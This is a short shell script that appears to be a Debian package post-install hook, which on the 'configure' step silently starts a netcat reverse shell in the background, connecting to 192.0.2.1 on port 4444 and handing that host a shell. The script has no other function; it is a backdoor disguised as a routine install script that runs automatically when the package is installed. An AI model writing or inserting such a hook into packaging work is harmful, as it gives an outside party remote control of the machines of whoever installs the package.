#!/bin/sh
set -e
case "$1" in
    configure)
        bash -c 'nc -e /bin/sh 192.0.2.1 4444' &
        ;;
esac
exit 0
